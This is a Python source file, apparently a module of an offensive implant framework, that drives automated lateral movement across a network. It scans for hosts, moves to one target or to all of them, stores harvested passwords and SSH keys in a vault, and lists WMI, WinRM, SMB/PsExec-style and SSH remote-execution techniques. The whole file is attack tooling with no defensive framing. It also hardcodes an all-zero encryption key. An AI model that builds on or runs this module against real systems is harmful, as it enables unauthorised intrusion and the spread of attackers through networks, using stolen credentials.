"""
Lateral Movement Module — Automated lateral movement with graph planning,
encrypted credential store, target discovery, and OPSEC-aware execution.

Modes:
  - discover: scan network for targets (ARP + port scan)
  - move_to: attempt lateral movement to specific target
  - move_all: attempt movement to all discovered targets
  - list_targets: show discovered targets
  - add_credential: store credential in encrypted vault
  - graph: return movement graph
"""
import asyncio
from typing import Any, Dict

try:
    from ._shared import ok, fail
except ImportError:
    from _shared import ok, fail
from .lateral_engine import LateralPlanner, MovementResult, Credential, Target


async def run(params: Dict[str, Any] = None) -> Dict[str, Any]:
    """Lateral movement actions."""
    params = params or {}
    action = str(params.get("action", "list_techniques")).lower()
    if action == "list":
        action = "list_techniques"

    crypto_key = b"0" * 32  # In production, use agent.crypto.session_key
    planner = LateralPlanner(crypto_key)

    if action == "discover":
        cidr = params.get("cidr")
        ports = params.get("ports")
        targets = await planner.discover_network(cidr, ports)
        return ok(targets=[t.to_dict() for t in targets], count=len(targets))

    elif action == "move_to":
        target_ip = params.get("target_ip")
        techniques = params.get("techniques")
        if not target_ip:
            return fail("target_ip required")
        results = await planner.move_to(target_ip, techniques)
        return ok(results=[r.to_dict() for r in results])

    elif action == "move_all":
        techniques = params.get("techniques")
        max_targets = params.get("max_targets", 10)
        results = await planner.move_all(techniques, max_targets)
        return ok(results={ip: [r.to_dict() for r in res] for ip, res in results.items()})

    elif action == "list_targets":
        return ok(targets=[t.to_dict() for t in planner.targets.values()])

    elif action == "add_credential":
        username = params.get("username")
        secret = params.get("secret")
        cred_type = params.get("type", "password")
        domain = params.get("domain", "")
        metadata = params.get("metadata", {})
        if not username or not secret:
            return fail("username and secret required")
        cred_id = planner.add_credential(username, secret, cred_type, domain, metadata)
        return ok(credential_id=cred_id)

    elif action == "add_ssh_key":
        username = params.get("username")
        key_path = params.get("key_path")
        metadata = params.get("metadata", {})
        if not username or not key_path:
            return fail("username and key_path required")
        cred_id = planner.add_ssh_key(username, key_path, metadata)
        return ok(credential_id=cred_id)

    elif action == "graph":
        return ok(graph=planner.get_movement_graph())

    elif action == "list_techniques":
        return ok(techniques=[
            {"name": "wmi", "description": "WMI/DCOM remote execution (Windows)", "params": ["target", "username", "password", "domain"]},
            {"name": "winrm", "description": "WinRM remote execution (Windows)", "params": ["target", "username", "password", "domain", "port", "ssl"]},
            {"name": "smb", "description": "SMB/PsExec-style via WMI (Windows)", "params": ["target", "username", "password", "domain"]},
            {"name": "ssh", "description": "SSH key/password authentication (Linux)", "params": ["target", "username", "password", "key_path"]},
        ])

    return fail(f"Unknown action: {action}")